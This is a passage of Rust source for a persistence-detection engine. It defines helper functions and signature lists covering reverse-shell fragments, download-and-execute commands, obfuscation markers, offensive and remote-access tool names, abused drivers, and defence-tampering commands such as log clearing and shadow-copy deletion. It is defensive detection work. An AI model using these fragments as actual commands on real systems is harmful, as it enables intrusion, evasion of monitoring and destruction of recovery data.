//! Knowledge rules: what known-bad persistence looks like. Each rule has an
//! id, the ATT&CK technique it maps to, a level and a predicate over the
//! normalised row. Rules only ever add evidence; the stock lists in
//! [`super::known_good`] are what take it away.
//!
//! Ids: `H1xxx` Windows only, `H2xxx` Linux only, `H3xxx` both systems.

use super::normalize::{DirFamily, NameClass, Os, Row, State};

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Level {
    Low,
    Medium,
    High,
}

impl Level {
    /// The level is the author's claim about the pattern and decides the
    /// state a rule gives (`significant`, `candidate`); what the rule adds to
    /// `hunt_score` is measured per rule and per system in
    /// [`super::measured`], never taken from the level.
    pub fn label(self) -> &'static str {
        match self {
            Level::High => "high",
            Level::Medium => "medium",
            Level::Low => "low",
        }
    }
}

pub struct Rule {
    pub id: &'static str,
    pub attack: &'static str,
    pub level: Level,
    pub title: &'static str,
    check: fn(&Row) -> bool,
}

impl Rule {
    pub fn matches(&self, row: &Row) -> bool {
        (self.check)(row)
    }
}

impl std::fmt::Debug for Rule {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{} {} ({})", self.id, self.title, self.attack)
    }
}

// ───────────────────────────── helpers ──────────────────────────────────────

fn any(hay: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| hay.contains(n))
}

/// Tokens of a command: split on whitespace, quotes, commas, parentheses and
/// pipes; a token is matched whole so `nc` never matches `sync`.
fn tokens(s: &str) -> impl Iterator<Item = &str> {
    s.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ',' | '(' | ')' | '|' | ';' | '&' | '<' | '>' | '='))
        .filter(|t| !t.is_empty())
}

fn stem(name: &str) -> &str {
    match name.rfind('.') {
        Some(i) if i > 0 => &name[..i],
        _ => name,
    }
}

/// Names of tools that are also ordinary words of a command line: `/v Level`
/// is a value of the registry, `level=5` a parameter of `netsh trace`, `echo
/// level auto` what a fan is told. As a word alone they name nothing; as the
/// image, or as a word with a path or `.exe`, they name the tool.
const TOOL_NAMES_THAT_ARE_WORDS: &[&str] = &["level", "tor", "beacon", "empire", "bore", "venom", "certify"];

/// The image or any token (by stem, path stripped) is one of `names`.
/// On Windows a word that starts with `/` or `-` is a switch, not a tool:
/// `robocopy … /NC` is "no class", not netcat.
fn has_tool(row: &Row, names: &[&str]) -> bool {
    if names.contains(&stem(&row.image_name)) {
        return true;
    }
    tokens(&row.command_lower).any(|t| {
        if row.os == Os::Windows && t.starts_with(['/', '-']) {
            return false;
        }
        let base = t.rsplit(['\\', '/']).next().unwrap_or(t);
        let name = stem(base);
        names.contains(&name) && (!TOOL_NAMES_THAT_ARE_WORDS.contains(&name) || base.len() != t.len() || base.ends_with(".exe"))
    })
}

/// A Windows command with what hides a word taken out of it: the carets `cmd`
/// drops, doubled quotes, the `.exe` of a tool, the space after a comma, runs
/// of spaces. `c^ertutil.exe  -urlcache` and `comsvcs.dll, MiniDump` read as
/// the needles are written.
fn plain(cmd: &str) -> String {
    let mut s = cmd.replace('^', "").replace("\"\"", "").replace(".exe ", " ").replace(".exe\"", "\"");
    for (from, to) in [(", ", ","), ("  ", " ")] {
        while s.contains(from) {
            s = s.replace(from, to);
        }
    }
    s
}

/// The command says one of `needles`, as written or, on Windows, once what
/// hides a word is taken out.
fn says(row: &Row, needles: &[&str]) -> bool {
    let cmd = &row.command_lower;
    any(cmd, needles) || (row.os == Os::Windows && (cmd.contains('^') || cmd.contains("\"\"") || cmd.contains(".exe") || cmd.contains(", ") || cmd.contains("  ")) && any(&plain(cmd), needles))
}

/// A caret between two letters: `p^owershell`. `cmd` drops it; a search for the word does not.
fn caret_in_a_word(cmd: &str) -> bool {
    cmd.as_bytes().windows(3).any(|w| w[1] == b'^' && w[0].is_ascii_alphabetic() && w[2].is_ascii_alphabetic())
}

/// What a PowerShell command line asks for, however its parameters are
/// spelled: `-` or `/`, any prefix PowerShell accepts (`-w`, `-win`, `-ex`,
/// `-e`, `-en`), the value quoted or not.
#[derive(Default)]
struct PowerShell {
    hidden: bool,
    bypass: bool,
    encoded: bool,
}

fn powershell(cmd: &str) -> Option<PowerShell> {
    let cmd = plain(cmd);
    let at = cmd.find("powershell").or_else(|| cmd.find("pwsh"))?;
    let words: Vec<&str> = cmd[at..].split_whitespace().map(|w| w.trim_matches(|c| c == '"' || c == '\'')).collect();
    let mut ps = PowerShell::default();
    for (i, word) in words.iter().enumerate() {
        let Some(name) = word.strip_prefix(['-', '/', '\u{2013}', '\u{2014}']) else { continue };
        let next = words.get(i + 1).copied().unwrap_or("");
        let short_for = |full: &str, least: usize| name.len() >= least && full.starts_with(name);
        if short_for("windowstyle", 1) && (next.starts_with('h') || next == "1") {
            ps.hidden = true;
        }
        if (short_for("executionpolicy", 2) || name == "ep") && matches!(next, "bypass" | "unrestricted") {
            ps.bypass = true;
        }
        if (name == "e" || name == "ec" || short_for("encodedcommand", 2)) && next.len() >= 16 && next.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')) {
            ps.encoded = true;
        }
    }
    Some(ps)
}

/// A pipe into an interpreter: `| sh`, `|bash`, `| sudo /bin/bash`, `| python3 -`.
fn piped_to_interpreter(cmd: &str) -> bool {
    cmd.match_indices('|').any(|(at, _)| {
        let mut rest = cmd[at + 1..].trim_start();
        rest = rest.strip_prefix("sudo ").unwrap_or(rest).trim_start();
        for dir in ["/usr/local/bin/", "/usr/bin/", "/bin/"] {
            rest = rest.strip_prefix(dir).unwrap_or(rest);
        }
        let word = rest.split(|c: char| c.is_whitespace() || matches!(c, ';' | '&' | ')' | '"' | '\'')).next().unwrap_or("");
        matches!(word, "sh" | "bash" | "dash" | "zsh" | "ksh" | "perl" | "php" | "ruby" | "node") || (word.starts_with("python") && word[6..].bytes().all(|b| b.is_ascii_digit() || b == b'.'))
    })
}

/// `curl` or `wget` asked for something on the network: a URL, or a bare address.
fn fetches(cmd: &str) -> bool {
    if !any(cmd, &["curl ", "wget ", "curl.exe ", "wget.exe "]) {
        return false;
    }
    any(cmd, &["http://", "https://", "ftp://"])
        || tokens(cmd).any(|t| {
            let host = t.split(['/', ':']).next().unwrap_or("");
            host.split('.').count() == 4 && host.split('.').all(|n| !n.is_empty() && n.len() <= 3 && n.bytes().all(|b| b.is_ascii_digit()))
        })
}

/// What was fetched is kept as a file or run: written somewhere (not thrown
/// away), made executable, or handed to an interpreter.
fn fetched_is_kept_or_run(cmd: &str) -> bool {
    // (`-O -`, `-O-`, `-o -`: the standard output, which is a file only when it is sent to one)
    let to_stdout = |rest: &str| rest.strip_prefix('-').is_some_and(|after| after.is_empty() || after.starts_with(char::is_whitespace));
    let written = [" -o ", " -o/", " --output ", " --output-document", " > "].iter().any(|flag| {
        cmd.match_indices(flag).any(|(at, f)| {
            let rest = cmd[at + f.len()..].trim_start_matches(['=', ' ']);
            !rest.starts_with("/dev/null") && !to_stdout(rest)
        })
    });
    written || piped_to_interpreter(cmd) || any(cmd, &["chmod ", "&& ./", "; ./", "&& sh ", "&& bash ", "; sh ", "; bash ", "<(curl", "<(wget", "$(curl", "$(wget", "`curl", "`wget", "| tar ", "|tar "])
}

/// The command an SSH key forces: the text of its `command="…"` option.
fn forced_command(raw: &str) -> Option<&str> {
    let rest = raw.split_once("command=\"")?.1;
    Some(rest.split_once('"').map(|x| x.0).unwrap_or(rest))
}

/// A BITS job that only downloads: its row carries the address of the file, and
/// the names a content network gives its files are hashes.
fn bits_download(row: &Row) -> bool {
    row.technique == "bits_job" && ["http://", "https://", "ftp://"].iter().any(|p| row.command_lower.trim_start().starts_with(p))
}

fn is_browser_technique(row: &Row) -> bool {
    row.technique == "browser_extension" || row.technique.starts_with("browser:")
}

fn is_windows(row: &Row) -> bool {
    row.os == Os::Windows && !is_browser_technique(row)
}

fn is_linux(row: &Row) -> bool {
    row.os == Os::Linux && !is_browser_technique(row)
}

fn runs_code(row: &Row) -> bool {
    !is_browser_technique(row) && !row.image.is_empty()
}

const WINDOWS_SCRIPT_EXT: &[&str] = &[".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh", ".bat", ".cmd", ".hta", ".py", ".pyw", ".sct"];
const DISGUISE_EXT: &[&str] = &[".txt", ".dat", ".bin", ".tmp", ".log", ".jpg", ".jpeg", ".png", ".gif", ".pdf", ".doc", ".docx", ".xml", ".ini", ".db", ".cache"];
/// What a double extension ends with: executables, scripts and shortcuts.
/// Not a library: nobody is asked to double-click one, and the libraries of
/// .NET are named with dots (`Ionic.Zip.dll`, `Aspose.Pdf.dll`, `System.Xml.dll`).
const DOUBLE_EXT_LAST: &[&str] = &[".exe", ".scr", ".com", ".pif", ".bat", ".cmd", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".ps1", ".lnk", ".msi"];

/// File types a web server sends as they are: none of them is a page to run.
const IIS_STATIC_EXT: &[&str] = &["jpg", "jpeg", "png", "gif", "bmp", "ico", "svg", "webp", "css", "js", "map", "txt", "log", "pdf", "woff", "woff2", "ttf", "eot", "zip"];

/// Windows techniques that load a DLL into a privileged or ubiquitous process.
const DLL_TECHNIQUES: &[&str] = &[
    "appinit_dlls",
    "appinit_dlls__wow6432node_",
    "appcertdlls_properties_",
    "lsa_packages",
    // (the names the LSA rows carry: one per value)
    "lsa_authentication_packages",
    "lsa_security_packages",
    "lsa_notification_packages",
    "lsa_security_packages__osconfig_",
    "security_support_provider",
    "winlogon_notify_dll",
    "network_provider_dll",
    "credential_provider",
    "print_monitor_dll",
    "time_provider_dll",
    "netsh_helper_dll",
    // (a native module of IIS is a DLL in every worker process of the web server)
    "iis_module",
    "servicedll_hijacking",
    "group_policy_extension_dll",
    "shellserviceobjectdelayload",
    "com_object_hijacking",
    "com_treatas_redirect",
    "shell_extension___bho",
    "mpnotify",
    "chmhelperdll",
    "hijacking_of_hhctrl_ocx",
    "natural_language_development_platform_6_dll_override_path",
    "_net_cor_profiler",
];

/// Slots that are empty on a stock system: anything in them is worth a look.
const RARE_SLOTS: &[&str] = &[
    "service_failure_command",
    "_net_cor_profiler",
    "startup_folder_redirect",
    "command_processor_autorun_key",
    "appcertdlls_properties_",
    "appinit_dlls",
    "appinit_dlls__wow6432node_",
    "explorer_load_property",
    "user_init_mpr_logon_script",
    "terminal_server_startup_program",
    "hijacking_of_hhctrl_ocx",
    "chmhelperdll",
    "mpnotify",
    "natural_language_development_platform_6_dll_override_path",
    "policies_explorer_run_key",
    "winlogon_notify_dll",
    "silent_process_exit_monitor",
    "screensaver",
    // (the consumers that run nothing are not rows: what is left runs code)
    "wmi_event_subscription",
    // packages and providers the system loads into its own processes: the stock ones are known by name
    "lsa_authentication_packages",
    "lsa_security_packages",
    "lsa_notification_packages",
    "security_support_provider",
    "print_monitor_dll",
];

/// The medium rules that read what a command line does, not where its image
/// is: they speak for an entry that is stock only by its folder.
/// The rules that say one thing in several ways: the folder of what runs is
/// not one a program is installed in. A script there (`H1009`), a task of
/// SYSTEM there (`H1015`), a signed binary given a file there (`H1020`) and the
/// folder itself (`H3001`, `H3002`, `H3003`) read the same fact of the row, so
/// on one row they are one piece of evidence and not several: the points of a
/// row take the heaviest of them, where rules that read different facts add.
/// (Summing is what independent evidence does in log space; these are not
/// independent, each of them is true because the folder is what it is.)
pub const READS_THE_FOLDER: &[&str] = &["H1008", "H1009", "H1013", "H1015", "H1020", "H1027", "H2013", "H2020", "H2023", "H3001", "H3002", "H3003", "H3015"];

/// What the rules that fired on a row add to its score: every rule its own
/// points, and the rules of [`READS_THE_FOLDER`] the heaviest of theirs once.
pub fn points_of(fired: &[&'static Rule], points: impl Fn(&str) -> u32) -> u32 {
    let other: u32 = fired.iter().filter(|r| !READS_THE_FOLDER.contains(&r.id)).map(|r| points(r.id)).sum();
    let folder = fired.iter().filter(|r| READS_THE_FOLDER.contains(&r.id)).map(|r| points(r.id)).max().unwrap_or(0);
    other + folder
}

pub const READS_THE_COMMAND: &[&str] = &["H1002", "H1012", "H1016", "H1022", "H1024", "H3008", "H3009", "H3011", "H3016", "H3017"];

/// Folders anybody can write to and nothing is installed in.
const WINDOWS_SCRATCH_IN_A_PATH: &[&str] = &["\\users\\public\\", "\\windows\\temp\\", "\\appdata\\local\\temp\\", "%temp%\\", "%tmp%\\", "%public%\\", "\\perflogs\\", "\\$recycle.bin\\"];
const RUNNABLE_EXT: &[&str] = &[".exe", ".dll", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".hta", ".inf", ".cpl", ".url", ".scr", ".jar", ".sct", ".msi", ".lnk", ".xll"];

/// A file of a scratch folder that the command names and is not its image:
/// what a trusted binary is given to run (`forfiles /c`, `pcalua -a`, `cmstp
/// /s x.inf`, `python /dev/shm/a.py -x /tmp/cfg`). Not what a command writes
/// to (`-o`, `>`), locks or logs, nor what it deletes.
fn names_a_scratch_file(r: &Row) -> bool {
    let cmd = &r.command_lower;
    if any(cmd, &[" del ", "rmdir ", " rd /s", "remove-item", "rm -f", "rm -rf", " erase ", " -delete", "tmpreaper"]) {
        return false;
    }
    let mut before = "";
    for word in cmd.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '{' | '}' | '(' | ')' | ';' | '|' | '&')).filter(|w| !w.is_empty()) {
        let was = std::mem::replace(&mut before, word);
        if r.image == word || r.image.ends_with(word) {
            continue;
        }
        let hit = match r.os {
            Os::Windows => WINDOWS_SCRATCH_IN_A_PATH.iter().any(|f| word.contains(f)) && RUNNABLE_EXT.iter().any(|e| word.ends_with(e)),
            _ => {
                ["/tmp/", "/dev/shm/", "/var/tmp/"].iter().any(|f| word.starts_with(f))
                    && !matches!(was, "-o" | ">" | ">>" | "2>" | "2>>" | "&>" | "--output" | "--log" | "--log-file" | "--logfile" | "--pidfile" | "--pid" | "-n" | "flock" | "cd" | "mkdir" | "touch" | "tee" | "-d" | "-C")
                    && ![".lock", ".pid", ".log", ".sock", ".socket", ".out", ".err", ".txt"].iter().any(|e| word.ends_with(e))
                    && !was.starts_with("--")
            }
        };
        if hit {
            return true;
        }
    }
    false
}

/// The helpers of `netsh` Windows ships: the ones the clean hosts carry, and
/// those of the features they do not have (wireless, mobile broadband, peer to peer).
const NETSH_HELPERS: &[&str] = &[
    "authfwcfg.dll", "dhcpcmonitor.dll", "dot3cfg.dll", "fwcfg.dll", "hnetmon.dll", "ifmon.dll", "netiohlp.dll", "nettrace.dll", "nshhttp.dll",
    "nshipsec.dll", "nshwfp.dll", "peerdistsh.dll", "rasmontr.dll", "rpcnsh.dll", "whhelper.dll", "wshelper.dll", "netkvmco.dll", "wcnnetsh.dll",
    "wlancfg.dll", "wwancfg.dll", "p2pnetsh.dll", "napmontr.dll", "nshdnsclient.dll", "dhcpcmonitor.dll", "netprofm.dll",
];

/// Drivers known for being brought along to be abused: signed, and with a hole
/// that gives the kernel to whoever loads them.
const ABUSED_DRIVERS: &[&str] = &["rtcore64.sys", "rtcore32.sys", "gdrv.sys", "dbutil_2_3.sys", "mhyprot2.sys", "zamguard64.sys", "zam64.sys", "aswarpot.sys", "truesight.sys", "kprocesshacker.sys", "iqvw64e.sys", "procexp152.sys", "ene.sys", "asio64.sys", "wnbios.sys"];

/// Names Linux malware is known by: miners and their watchdogs, bots, rootkits.
const LINUX_MALWARE_NAMES: &[&str] = &[
    "kinsing", "kdevtmpfsi", "kthreaddi", "watchbog", "kerberods", "sustes", "ddgs", "gcc.sh", "xorddos", "diamorphine", "reptile", "suterusu",
    "adore-ng", "kovid", "brokepkg", "nuk3gh0st", "bdvl", "azazel", "jynx2", "symbiote", "kaiten", "tsunami", "mirai", "dota3", "kswapd00",
];

/// Programs whose own name is one letter away from a system binary's:
/// `OSPPSVC.EXE` is Office's Software Protection Platform, beside Windows' `sppsvc.exe`.
const NEAR_NAMES_OF_REAL_PROGRAMS: &[&str] = &["osppsvc"];

/// One letter away: a letter more, a letter less, another letter, or two swapped.
fn one_letter_away(a: &str, b: &str) -> bool {
    let (a, b) = (a.as_bytes(), b.as_bytes());
    if a == b || a.len().abs_diff(b.len()) > 1 {
        return false;
    }
    let start = a.iter().zip(b).take_while(|(x, y)| x == y).count();
    let end = a[start..].iter().rev().zip(b[start..].iter().rev()).take_while(|(x, y)| x == y).count();
    let (ra, rb) = (&a[start..a.len() - end], &b[start..b.len() - end]);
    matches!((ra.len(), rb.len()), (1, 0) | (0, 1) | (1, 1)) || (ra.len() == 2 && rb.len() == 2 && ra[0] == rb[1] && ra[1] == rb[0])
}

/// The COM servers and shell extensions common software registers for one
/// user, in that user's own folders: where they are is not what is odd in them.
fn per_user_vendor_com(r: &Row) -> bool {
    // (a program installed for one user, in the folder Windows gives such installs, registered as the
    // server of its own class: how a desktop program answers a click on its notification)
    if r.technique == "com_object_hijacking" && r.image_ext == ".exe" && r.family == DirFamily::UserLocalAppData && r.image.to_lowercase().contains("\\appdata\\local\\programs\\") {
        return true;
    }
    matches!(r.technique.as_str(), "com_object_hijacking" | "shell_extension___bho" | "com_treatas_redirect")
        && matches!(r.family, DirFamily::UserLocalAppData | DirFamily::UserAppData)
        && any(
            &r.image,
            &[
                "\\appdata\\local\\microsoft\\onedrive\\",
                "\\appdata\\local\\microsoft\\teams\\",
                "\\appdata\\local\\microsoft\\teamsmeetingaddin\\",
                "\\appdata\\local\\microsoft\\teamsmeetingadd-in\\",
                "\\appdata\\local\\microsoft\\edgewebview\\",
                "\\appdata\\local\\dropbox\\",
                "\\appdata\\roaming\\dropbox\\",
                "\\appdata\\local\\google\\",
                "\\appdata\\roaming\\zoom\\",
                "\\appdata\\local\\webex\\",
            ],
        )
}

/// Tools that bring something from the network when given an address.
const FETCHERS: &[&str] = &[
    "mshta", "regsvr32", "rundll32", "certutil", "bitsadmin", "powershell", "pwsh", "wscript", "cscript", "msiexec", "curl", "wget",
    "installutil", "msbuild", "cmstp", "msxsl", "hh", "ieexec", "desktopimgdownldr", "certoc", "mpcmdrun", "esentutl", "expand", "extrac32",
    "finger", "ftp", "tftp", "appinstaller", "presentationhost", "xwizard", "iwr", "irm", "invoke-webrequest", "invoke-restmethod",
    "start-bitstransfer", "certreq", "scriptrunner", "odbcconf", "regasm", "regsvcs", "wmic", "diantz", "makecab", "winget",
];

/// Tools that load what a share holds as readily as a local file.
const UNC_LOADERS: &[&str] = &["regsvr32", "rundll32", "mshta", "msiexec", "wscript", "cscript", "installutil", "msbuild", "cmstp"];

/// Signed binaries that run a file somebody else wrote: the payload is their argument.
const PROXY_BINARIES: &[&str] = &["rundll32", "regsvr32", "mshta", "installutil", "regasm", "regsvcs", "msbuild", "odbcconf", "cmstp", "pcalua", "forfiles", "msxsl"];

const DEBUGGER_TECHNIQUES: &[&str] = &["image_file_execution_options", "silent_process_exit_monitor", "aedebug_custom_debugger", "windows_error_reporting_debugger"];

const KNOWN_DEBUGGERS: &[&str] = &[
    "vsjitdebugger.exe", "windbg.exe", "windbgx.exe", "ntsd.exe", "cdb.exe", "devenv.exe", "procdump.exe", "procdump64.exe", "drwtsn32.exe",
    "werfault.exe", "adplus.exe", "gflags.exe", "dbgsvc.exe", "msvsmon.exe", "x64dbg.exe", "x32dbg.exe", "ollydbg.exe", "ida64.exe",
    "windbgx.exe", "dnspy.exe", "rider64.exe",
];

const SYSTEM_BINARY_NAMES: &[&str] = &[
    "svchost.exe", "lsass.exe", "csrss.exe", "winlogon.exe", "services.exe", "wininit.exe", "smss.exe", "spoolsv.exe", "dllhost.exe",
    "taskhostw.exe", "taskhost.exe", "conhost.exe", "ctfmon.exe", "dwm.exe", "lsm.exe", "searchindexer.exe", "explorer.exe", "runtimebroker.exe",
    "sihost.exe", "fontdrvhost.exe", "wuauclt.exe", "msiexec.exe", "rundll32.exe", "audiodg.exe", "wmiprvse.exe", "dashost.exe", "cmd.exe",
    "powershell.exe", "taskmgr.exe", "mmc.exe", "regsvr32.exe", "mshta.exe", "wscript.exe", "cscript.exe", "certutil.exe", "wusa.exe",
    "sppsvc.exe", "securityhealthservice.exe", "msmpeng.exe", "userinit.exe", "logonui.exe", "lsaiso.exe", "wlms.exe", "svchost.dll",
];

const OFFENSIVE_TOOLS: &[&str] = &[
    "mimikatz", "mimilib", "mimidrv", "memssp", "nc", "ncat", "netcat", "nc64", "chisel", "ligolo", "ligolo-agent", "ligolo-ng", "frpc", "frps", "ngrok", "plink", "psexec",
    "psexesvc", "paexec", "meterpreter", "beacon", "sharphound", "bloodhound", "rubeus", "lazagne", "pwdump", "gsecdump", "wce", "quasar",
    "asyncrat", "njrat", "nanocore", "xmrig", "kryptex", "minerd", "cpuminer", "nbminer", "t-rex", "lolminer", "proxychains", "pupy",
    "koadic", "powercat", "nishang", "invoke-mimikatz", "sharpersist", "gost", "iox", "3proxy", "rsocx", "ew", "earthworm", "lcx", "htran",
    "regeorg", "neoreg", "tunna", "dnscat", "dnscat2", "iodine", "ptunnel", "powershdll", "sliver", "havoc", "mythic", "brute-ratel",
    "badrat", "covenant", "grunt", "merlin", "poshc2", "empire", "winpeas", "linpeas", "pspy", "pspy64", "socat", "revshell", "reverse-shell",
    "procdump", "nanodump", "dumpert", "safetykatz", "kekeo", "certify", "seatbelt", "sharpup", "sharpdpapi", "impacket", "secretsdump",
    "smbexec", "wmiexec", "atexec", "dcomexec", "evil-winrm", "crackmapexec", "netexec", "nxc", "kerbrute", "responder", "inveigh",
    "bettercap", "ettercap", "metasploit", "msfvenom", "cobaltstrike", "teamserver", "stowaway", "venom", "rathole", "nps", "npc",
    "localtonet", "bore", "pivotnacci", "sshuttle", "autossh", "tor", "torify",
];

const RMM_TOOLS: &[&str] = &[
    "anydesk", "teamviewer", "teamviewer_service", "tv_w32", "tv_x64", "screenconnect", "connectwise", "atera", "ateraagent", "splashtop",
    "srservice", "srmanager", "rustdesk", "ammyy", "aa_v3", "supremo", "meshagent", "meshcentral", "ultraviewer", "logmein", "lmiguardiansvc",
    "gotoassist", "g2a", "dameware", "dwrcs", "radmin", "rserver3", "remoteutilities", "rutserv", "rfusclient", "tightvnc", "tvnserver",
    "ultravnc", "winvnc", "realvnc", "vncserver", "nomachine", "nxservice", "zohoassist", "zaservice", "level", "level-windows", "pulseway",
    "syncro", "ninjarmm", "ninjarmmagent", "ninjaone", "n-able", "beanywhere", "kaseya", "agentmon", "dwagent", "action1", "action1_agent",
    "itarian", "simplehelp", "simplehelpservice", "tacticalrmm", "tacticalagent", "fleetdeck", "getscreen", "remotepc", "rpcservice",
    "showmypc", "chrome-remote-desktop", "remoting_host", "remoting_start_host", "aweray", "awesun", "todesk", "sunlogin", "sunloginclient",
    "parsec", "rdpwrap", "rdpwinst", "quickassist",
];

const SYNC_TOOLS: &[&str] = &["rclone", "megasync", "megacmd", "mega-cmd", "megaclient", "filezilla", "winscp", "cyberduck", "syncthing", "gdrive", "dropbox-uploader"];

const DOWNLOAD_EXECUTE: &[&str] = &[
    "-o /tmp", "-o /dev/shm", "-o /var/tmp",
    "bash -c \"$(curl", "bash -c \"$(wget", "sh -c \"$(curl", "sh -c \"$(wget", "$(curl ", "$(wget ", "`curl ", "`wget ",
    "certutil -urlcache", "certutil.exe -urlcache", "-urlcache -split", "certutil -decode", "certutil.exe -decode", "bitsadmin /transfer",
    "bitsadmin.exe /transfer", "start-bitstransfer", "invoke-webrequest", "downloadstring", "downloadfile", "net.webclient",
    "webclient).download", "system.net.webclient", "invoke-restmethod", "msiexec /i http", "msiexec.exe /i http", "msiexec /i https",
    "msiexec.exe /i https", "/q /i http", "desktopimgdownldr", "esentutl /y http", "mpcmdrun -downloadfile", "mpcmdrun.exe -downloadfile",
];

/// The command brings something from the network: `curl`, `wget` and their
/// kin as a word of it, an address, or a socket of the shell. A pipe into an
/// interpreter is a download run only beside one of these: `find /etc -type f
/// | sha256sum` and `journalctl -u app | python3 /opt/app/parse.py` are not.
fn names_a_download(cmd: &str) -> bool {
    any(cmd, &["http://", "https://", "ftp://", "/dev/tcp/", "/dev/udp/"])
        || tokens(cmd).any(|t| matches!(stem(t.rsplit(['\\', '/']).next().unwrap_or(t)), "curl" | "wget" | "fetch" | "lwp-download" | "aria2c" | "tftp" | "ftpget" | "scp" | "nc" | "ncat" | "netcat" | "socat"))
}

const REVERSE_SHELL: &[&str] = &[
    "/dev/tcp/", "/dev/udp/", "bash -i >&", "bash -i >& ", "sh -i >&", "mkfifo",
    "exec:sh", "exec:bash", "exec:'sh", "exec:\"sh", "exec:'bash", "pty.spawn", "import socket", "import pty", "use socket", "0<&196",
    "sockets.tcpclient", "new-object net.sockets", "tcpclient(", "system.net.sockets", "socket.socket(", "io.socket", "ruby -rsocket",
    "php -r '$sock", "fsockopen", "node -e \"require('net')", "require('child_process')", "-lvp", "-nlvp", "-lvnp", "zsh -c 'zmodload zsh/net/tcp",
    "ztcp ", "lua -e \"require('socket')", "awk 'begin {s = \"/inet/tcp", "openssl s_client -quiet -connect", "socat tcp", "socat openssl",
    "powershell -nop -c \"$client", "$client = new-object", "$stream = $client",
];

const OBFUSCATION: &[&str] = &[
    "base64 -d", "base64 --decode", "base64 -di", "| base64", "|base64", "xxd -r", "xxd -p -r", "openssl enc -d", "openssl base64 -d",
    "eval \"$(", "eval $(", "eval `", "eval(", "| sh -", "printf '\\x", "$'\\x", "frombase64string", " -encodedcommand", " -enc ",
    "-e aaa", "-e jab", "-e sqb", "-e iab", "-e caa", "-e dqb", "::decompress", "gzipstream", "deflatestream",
    "iex(", "invoke-expression", "[scriptblock]::create", "^p^o^w^e", "p^o^w", "c^m^d", "\"^\"", "chr(", "strreverse",
    "unescape(", "string.fromcharcode", "rot13", "tr 'a-za-z' 'n-za-mn-za-m'", "rev |", "| rev", "python -c \"exec(", "python3 -c \"exec(",
    "python -c 'exec(", "python3 -c 'exec(", "exec(base64", "exec(__import__('base64')", "exec(__import__(\"base64\")", "perl -e 'use mime::base64", "perl -mmime::base64",
];

/// What is obfuscation in a script and an ordinary word elsewhere: `consul
/// agent -retry-join 10.0.0.5` joins a cluster, `--replace` replaces a file.
const SCRIPT_OBFUSCATION: &[&str] = &["[char]", "-join", "replace('", "-replace"];

/// The command is PowerShell's or a script host's, or the row is a line of a PowerShell profile.
fn in_a_script_host(r: &Row) -> bool {
    powershell(&r.command_lower).is_some() || r.technique.contains("powershell") || any(&r.command_lower, &["mshta", "wscript", "cscript", "javascript:", "vbscript:"])
}

/// A character written as its hexadecimal code (`\x3c`, `\x30`): what `printf`,
/// `echo -e` and `$'…'` turn back into text. On Windows `\x3` is the start of a
/// folder or a file (`C:\Program Files\Vendor\x32\agent.exe`, `X3DAudio1_7.dll`,
/// `D:\x360ce`), so there it counts only after one of those three.
fn hex_escaped_text(r: &Row) -> bool {
    let cmd = &r.command_lower;
    match r.os {
        Os::Linux => cmd.contains("\\x3"),
        _ => ["printf", "echo -e", "$'"].iter().any(|decoder| cmd.find(*decoder).is_some_and(|at| cmd[at..].contains("\\x3"))),
    }
}

/// netcat told to run a program (`-e`, `-c`) or to listen on a port (`-l -p`),
/// or telnet given somewhere to go: the tool read as a word of the command, so
/// `rsync -e ssh`, `sync -c` and `ls -l -p` are not it. What netcat is told
/// ends where its command ends, at `|`, `;` or `&`: in `nc -z db 5432 && su -c
/// '/opt/app/run' app` the `-c` is of `su`.
fn netcat_or_telnet_shell(cmd: &str) -> bool {
    cmd.split(['|', ';', '&']).any(|one| {
        let words: Vec<&str> = one.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')')).filter(|w| !w.is_empty()).collect();
        words.iter().enumerate().any(|(i, word)| {
            let rest = &words[i + 1..];
            match stem(word.rsplit(['\\', '/']).next().unwrap_or(word)) {
                "nc" | "ncat" | "netcat" | "nc64" => rest.iter().any(|a| matches!(*a, "-e" | "-c" | "--exec" | "--sh-exec")) || (rest.contains(&"-l") && rest.contains(&"-p")),
                "telnet" => !rest.is_empty(),
                _ => false,
            }
        })
    })
}

const DEFENCE_TAMPERING: &[&str] = &[
    "set-mppreference", "add-mppreference", "disablerealtimemonitoring", "disableioavprotection", "disablebehaviormonitoring", "exclusionpath",
    "netsh advfirewall set", "netsh firewall set opmode", "netsh advfirewall firewall add rule", "sc stop windefend", "sc config windefend",
    "sc delete windefend", "sc stop wuauserv", "sc stop sense", "sc stop eventlog", "sc config eventlog", "wevtutil cl", "wevtutil.exe cl",
    "clear-eventlog", "vssadmin delete shadows", "vssadmin.exe delete shadows", "wmic shadowcopy delete", "wbadmin delete catalog",
    "wbadmin delete systemstatebackup", "bcdedit /set {default} recoveryenabled no", "bcdedit /set {default} bootstatuspolicy ignoreallfailures",
    "cipher /w", "fsutil usn deletejournal", "auditpol /clear", "auditpol /set", "reg delete hklm\\system\\currentcontrolset\\services\\eventlog",
    "taskkill /im msmpeng", "taskkill /f /im msmpeng", "disableantispyware", "disableantivirus", "tamperprotection", "iptables -f", "iptables -p input accept",
    "iptables --flush", "nft flush ruleset", "ufw disable", "setenforce 0", "auditctl -e 0", "auditctl -d", "systemctl stop auditd", "systemctl disable auditd",
    "systemctl mask auditd", "service auditd stop", "systemctl stop rsyslog", "systemctl disable rsyslog", "systemctl stop falco", "systemctl stop osqueryd",
    "systemctl stop wazuh", "systemctl stop clamav", "systemctl stop apparmor", "aa-teardown", "aa-disable", "killall -9 auditd", "pkill auditd", "pkill -9 auditd",
    "echo 0 > /proc/sys/kernel/yama", "kernel.yama.ptrace_scope=0", "sysctl -w kernel.yama", "chattr +i /etc/", "history -c", "histfile=/dev/null",
    "unset histfile", "histsize=0", "set +o history", ": > /var/log/", "cat /dev/null > /var/log/", "cp /dev/null /var/log/", "rm -rf /var/log", "rm -f /var/log", "truncate -s 0 /var/log", "shred /var/log",
